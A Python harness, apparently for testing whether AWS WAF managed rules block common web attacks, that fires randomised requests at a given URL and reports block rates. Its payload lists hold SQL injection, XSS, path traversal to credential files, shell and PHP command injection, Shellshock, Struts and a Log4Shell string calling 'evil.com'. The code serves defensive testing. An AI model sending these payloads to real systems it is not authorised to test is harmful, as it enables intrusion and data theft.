#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
AWS WAF Load Testing Harness
Tests AWS Managed Rules Core Rule Set and Known Bad Inputs
with random distribution across different attack vectors.
"""

import requests
import random
import time
import argparse
import json
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor, as_completed
from collections import defaultdict
import urllib3

# Disable SSL warnings for load testing
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


class WAFLoadTester:
    """Load testing harness for AWS WAF rules"""

    def __init__(self, target_url, num_requests=100, concurrency=10, timeout=10):
        self.target_url = target_url.rstrip('/')
        self.num_requests = num_requests
        self.concurrency = concurrency
        self.timeout = timeout
        self.results = {
            'total': 0,
            'blocked': 0,
            'allowed': 0,
            'errors': 0,
            'by_rule_type': defaultdict(lambda: {'sent': 0, 'blocked': 0, 'allowed': 0}),
            'response_codes': defaultdict(int),
            'start_time': None,
            'end_time': None
        }

    # AWS Core Rule Set - SQL Injection Tests
    SQL_INJECTION_TESTS = [
        {
            'name': 'SQLi_QUERYARGUMENTS',
            'method': 'GET',
            'path': '/search',
            'params': {'q': "1' OR '1'='1"},
            'description': 'SQL injection in query string'
        },
        {
            'name': 'SQLi_BODY',
            'method': 'POST',
            'path': '/login',
            'data': {'username': "admin'--", 'password': 'test'},
            'description': 'SQL injection in POST body'
        },
        {
            'name': 'SQLi_UNION',
            'method': 'GET',
            'path': '/api/user',
            'params': {'id': "1 UNION SELECT NULL,NULL,NULL--"},
            'description': 'SQL injection with UNION'
        },
        {
            'name': 'SQLi_COOKIE',
            'method': 'GET',
            'path': '/',
            'cookies': {'session': "1' OR 1=1--"},
            'description': 'SQL injection in cookies'
        },
    ]

    # AWS Core Rule Set - Cross-Site Scripting Tests
    XSS_TESTS = [
        {
            'name': 'XSS_QUERYARGUMENTS',
            'method': 'GET',
            'path': '/search',
            'params': {'q': '<script>alert("XSS")</script>'},
            'description': 'XSS in query string'
        },
        {
            'name': 'XSS_BODY',
            'method': 'POST',
            'path': '/comment',
            'data': {'comment': '<img src=x onerror=alert(1)>'},
            'description': 'XSS in POST body'
        },
        {
            'name': 'XSS_COOKIE',
            'method': 'GET',
            'path': '/',
            'cookies': {'user': '<script>alert(document.cookie)</script>'},
            'description': 'XSS in cookies'
        },
        {
            'name': 'XSS_EVENT_HANDLER',
            'method': 'GET',
            'path': '/profile',
            'params': {'name': '<body onload=alert(1)>'},
            'description': 'XSS with event handler'
        },
    ]

    # AWS Core Rule Set - Local File Inclusion Tests
    LFI_TESTS = [
        {
            'name': 'LFI_QUERYARGUMENTS',
            'method': 'GET',
            'path': '/download',
            'params': {'file': '../../../etc/passwd'},
            'description': 'Local file inclusion'
        },
        {
            'name': 'LFI_URI',
            'method': 'GET',
            'path': '/../../etc/passwd',
            'description': 'Path traversal in URI'
        },
        {
            'name': 'LFI_WINDOWS',
            'method': 'GET',
            'path': '/download',
            'params': {'file': '..\\..\\..\\windows\\system32\\config\\sam'},
            'description': 'Windows path traversal'
        },
    ]

    # AWS Core Rule Set - Remote Code Execution Tests
    RCE_TESTS = [
        {
            'name': 'RCE_UNIX_SHELL',
            'method': 'GET',
            'path': '/api/exec',
            'params': {'cmd': '; cat /etc/passwd'},
            'description': 'Unix shell command injection'
        },
        {
            'name': 'RCE_PHP',
            'method': 'POST',
            'path': '/upload',
            'data': {'code': '<?php system($_GET["cmd"]); ?>'},
            'description': 'PHP code injection'
        },
        {
            'name': 'RCE_EVAL',
            'method': 'GET',
            'path': '/api/calc',
            'params': {'expr': '__import__("os").system("whoami")'},
            'description': 'Code execution via eval'
        },
    ]

    # AWS Core Rule Set - HTTP Protocol Violations
    PROTOCOL_ATTACK_TESTS = [
        {
            'name': 'PROTOCOL_ATTACK_HEADER',
            'method': 'GET',
            'path': '/',
            'headers': {'Content-Length': '-1'},
            'description': 'Invalid Content-Length header'
        },
        {
            'name': 'PROTOCOL_ATTACK_MULTIPLE_HEADERS',
            'method': 'GET',
            'path': '/',
            'headers': {'Host': 'example.com\r\nX-Injected: true'},
            'description': 'HTTP header injection'
        },
    ]

    # AWS Known Bad Inputs - Scanner Detection
    SCANNER_TESTS = [
        {
            'name': 'SCANNER_NIKTO',
            'method': 'GET',
            'path': '/',
            'headers': {'User-Agent': 'Nikto/2.1.6'},
            'description': 'Nikto vulnerability scanner'
        },
        {
            'name': 'SCANNER_NMAP',
            'method': 'GET',
            'path': '/',
            'headers': {'User-Agent': 'Nmap Scripting Engine'},
            'description': 'Nmap scanner'
        },
        {
            'name': 'SCANNER_SQLMAP',
            'method': 'GET',
            'path': '/',
            'headers': {'User-Agent': 'sqlmap/1.0'},
            'description': 'SQLMap scanner'
        },
        {
            'name': 'SCANNER_BURP',
            'method': 'GET',
            'path': '/',
            'headers': {'User-Agent': 'Burp Suite Professional'},
            'description': 'Burp Suite scanner'
        },
    ]

    # AWS Known Bad Inputs - Known Exploit Attempts
    EXPLOIT_TESTS = [
        {
            'name': 'EXPLOIT_SHELLSHOCK',
            'method': 'GET',
            'path': '/',
            'headers': {'User-Agent': '() { :; }; echo vulnerable'},
            'description': 'Shellshock exploit attempt'
        },
        {
            'name': 'EXPLOIT_LOG4J',
            'method': 'GET',
            'path': '/',
            'headers': {'X-Api-Version': '${jndi:ldap://evil.com/a}'},
            'description': 'Log4Shell exploit attempt'
        },
        {
            'name': 'EXPLOIT_STRUTS',
            'method': 'GET',
            'path': '/',
            'params': {'redirect': '%{#context["com.opensymphony.xwork2.dispatcher.HttpServletResponse"]}'},
            'description': 'Apache Struts exploit'
        },
    ]

    # AWS Core Rule Set - Session Fixation
    SESSION_FIXATION_TESTS = [
        {
            'name': 'SESSION_FIXATION',
            'method': 'GET',
            'path': '/login',
            'params': {'PHPSESSID': 'attacker_session_id'},
            'description': 'Session fixation attempt'
        },
    ]

    def get_all_test_categories(self):
        """Return all test categories with their tests"""
        return {
            'SQLi': self.SQL_INJECTION_TESTS,
            'XSS': self.XSS_TESTS,
            'LFI': self.LFI_TESTS,
            'RCE': self.RCE_TESTS,
            'PROTOCOL': self.PROTOCOL_ATTACK_TESTS,
            'SCANNER': self.SCANNER_TESTS,
            'EXPLOIT': self.EXPLOIT_TESTS,
            'SESSION': self.SESSION_FIXATION_TESTS,
        }

    def get_random_test(self):
        """Select a random test from all categories"""
        categories = self.get_all_test_categories()
        category = random.choice(list(categories.keys()))
        test = random.choice(categories[category])
        return category, test

    def execute_test(self, category, test):
        """Execute a single test request"""
        url = self.target_url + test.get('path', '/')
        method = test.get('method', 'GET')
        params = test.get('params', {})
        data = test.get('data', {})
        headers = test.get('headers', {})
        cookies = test.get('cookies', {})

        # Add some randomization to make tests more realistic
        headers['X-Request-ID'] = f"test-{random.randint(10000, 99999)}"

        try:
            start_time = time.time()

            if method == 'GET':
                response = requests.get(
                    url,
                    params=params,
                    headers=headers,
                    cookies=cookies,
                    timeout=self.timeout,
                    verify=False,
                    allow_redirects=False
                )
            elif method == 'POST':
                response = requests.post(
                    url,
                    params=params,
                    data=data,
                    headers=headers,
                    cookies=cookies,
                    timeout=self.timeout,
                    verify=False,
                    allow_redirects=False
                )
            else:
                response = requests.request(
                    method,
                    url,
                    params=params,
                    data=data,
                    headers=headers,
                    cookies=cookies,
                    timeout=self.timeout,
                    verify=False,
                    allow_redirects=False
                )

            duration = time.time() - start_time

            # WAF typically returns 403 when blocking
            is_blocked = response.status_code == 403

            result = {
                'category': category,
                'test_name': test['name'],
                'description': test['description'],
                'status_code': response.status_code,
                'blocked': is_blocked,
                'duration': duration,
                'timestamp': datetime.now().isoformat()
            }

            return result

        except requests.exceptions.Timeout:
            return {
                'category': category,
                'test_name': test['name'],
                'description': test['description'],
                'status_code': 0,
                'blocked': False,
                'error': 'Timeout',
                'timestamp': datetime.now().isoformat()
            }
        except Exception as e:
            return {
                'category': category,
                'test_name': test['name'],
                'description': test['description'],
                'status_code': 0,
                'blocked': False,
                'error': str(e),
                'timestamp': datetime.now().isoformat()
            }

    def update_results(self, result):
        """Update aggregate results"""
        self.results['total'] += 1

        if 'error' in result:
            self.results['errors'] += 1
        else:
            status_code = result['status_code']
            self.results['response_codes'][status_code] += 1

            if result['blocked']:
                self.results['blocked'] += 1
                self.results['by_rule_type'][result['category']]['blocked'] += 1
            else:
                self.results['allowed'] += 1
                self.results['by_rule_type'][result['category']]['allowed'] += 1

        self.results['by_rule_type'][result['category']]['sent'] += 1

    def run_sequential(self):
        """Run tests sequentially"""
        print(f"\n{'='*80}")
        print(f"Starting Sequential Load Test")
        print(f"Target: {self.target_url}")
        print(f"Total Requests: {self.num_requests}")
        print(f"{'='*80}\n")

        self.results['start_time'] = datetime.now()

        for i in range(self.num_requests):
            category, test = self.get_random_test()
            result = self.execute_test(category, test)
            self.update_results(result)

            # Print progress
            if (i + 1) % 10 == 0:
                blocked_pct = (self.results['blocked'] / (i + 1)) * 100
                print(f"Progress: {i+1}/{self.num_requests} | "
                      f"Blocked: {self.results['blocked']} ({blocked_pct:.1f}%)")

        self.results['end_time'] = datetime.now()

    def run_concurrent(self):
        """Run tests concurrently"""
        print(f"\n{'='*80}")
        print(f"Starting Concurrent Load Test")
        print(f"Target: {self.target_url}")
        print(f"Total Requests: {self.num_requests}")
        print(f"Concurrency: {self.concurrency}")
        print(f"{'='*80}\n")

        self.results['start_time'] = datetime.now()

        with ThreadPoolExecutor(max_workers=self.concurrency) as executor:
            # Submit all requests
            futures = []
            for i in range(self.num_requests):
                category, test = self.get_random_test()
                future = executor.submit(self.execute_test, category, test)
                futures.append(future)

            # Process results as they complete
            completed = 0
            for future in as_completed(futures):
                result = future.result()
                self.update_results(result)
                completed += 1

                # Print progress
                if completed % 10 == 0:
                    blocked_pct = (self.results['blocked'] / completed) * 100
                    print(f"Progress: {completed}/{self.num_requests} | "
                          f"Blocked: {self.results['blocked']} ({blocked_pct:.1f}%)")

        self.results['end_time'] = datetime.now()

    def print_report(self):
        """Print detailed test report"""
        duration = (self.results['end_time'] - self.results['start_time']).total_seconds()

        print(f"\n{'='*80}")
        print(f"WAF LOAD TEST REPORT")
        print(f"{'='*80}")
        print(f"\nTest Configuration:")
        print(f"  Target URL: {self.target_url}")
        print(f"  Total Requests: {self.results['total']}")
        print(f"  Concurrency: {self.concurrency}")
        print(f"  Duration: {duration:.2f} seconds")
        print(f"  Requests/sec: {self.results['total'] / duration:.2f}")

        print(f"\nOverall Results:")
        print(f"  Total Requests: {self.results['total']}")
        print(f"  Blocked (403): {self.results['blocked']} ({self.results['blocked']/self.results['total']*100:.1f}%)")
        print(f"  Allowed: {self.results['allowed']} ({self.results['allowed']/self.results['total']*100:.1f}%)")
        print(f"  Errors: {self.results['errors']}")

        print(f"\nResponse Code Distribution:")
        for code in sorted(self.results['response_codes'].keys()):
            count = self.results['response_codes'][code]
            pct = (count / self.results['total']) * 100
            print(f"  {code}: {count} ({pct:.1f}%)")

        print(f"\nResults by Attack Category:")
        print(f"  {'Category':<15} {'Sent':<8} {'Blocked':<10} {'Allowed':<10} {'Block Rate':<12}")
        print(f"  {'-'*60}")

        for category in sorted(self.results['by_rule_type'].keys()):
            stats = self.results['by_rule_type'][category]
            sent = stats['sent']
            blocked = stats['blocked']
            allowed = stats['allowed']
            block_rate = (blocked / sent * 100) if sent > 0 else 0

            print(f"  {category:<15} {sent:<8} {blocked:<10} {allowed:<10} {block_rate:.1f}%")

        print(f"\n{'='*80}\n")

    def save_results(self, filename):
        """Save detailed results to JSON file"""
        output = {
            'configuration': {
                'target_url': self.target_url,
                'num_requests': self.num_requests,
                'concurrency': self.concurrency,
            },
            'summary': {
                'total': self.results['total'],
                'blocked': self.results['blocked'],
                'allowed': self.results['allowed'],
                'errors': self.results['errors'],
                'start_time': self.results['start_time'].isoformat(),
                'end_time': self.results['end_time'].isoformat(),
                'duration_seconds': (self.results['end_time'] - self.results['start_time']).total_seconds(),
            },
            'response_codes': dict(self.results['response_codes']),
            'by_category': dict(self.results['by_rule_type']),
        }

        with open(filename, 'w') as f:
            json.dump(output, f, indent=2)

        print(f"Results saved to: {filename}")


def main():
    parser = argparse.ArgumentParser(
        description='AWS WAF Load Testing Harness',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  # Run 100 requests with 10 concurrent workers
  %(prog)s https://example.com -n 100 -c 10

  # Run 500 requests sequentially and save results
  %(prog)s https://example.com -n 500 -s -o results.json

  # Run 1000 requests with 50 concurrent workers
  %(prog)s https://example.com -n 1000 -c 50
        """
    )

    parser.add_argument(
        'url',
        help='Target URL (e.g., https://example.com)'
    )
    parser.add_argument(
        '-n', '--num-requests',
        type=int,
        default=100,
        help='Number of requests to send (default: 100)'
    )
    parser.add_argument(
        '-c', '--concurrency',
        type=int,
        default=10,
        help='Number of concurrent workers (default: 10)'
    )
    parser.add_argument(
        '-s', '--sequential',
        action='store_true',
        help='Run tests sequentially instead of concurrently'
    )
    parser.add_argument(
        '-o', '--output',
        help='Save results to JSON file'
    )
    parser.add_argument(
        '-t', '--timeout',
        type=int,
        default=10,
        help='Request timeout in seconds (default: 10)'
    )

    args = parser.parse_args()

    # Create tester instance
    tester = WAFLoadTester(
        target_url=args.url,
        num_requests=args.num_requests,
        concurrency=args.concurrency,
        timeout=args.timeout
    )

    # Run tests
    if args.sequential:
        tester.run_sequential()
    else:
        tester.run_concurrent()

    # Print report
    tester.print_report()

    # Save results if requested
    if args.output:
        tester.save_results(args.output)


if __name__ == '__main__':
    main()
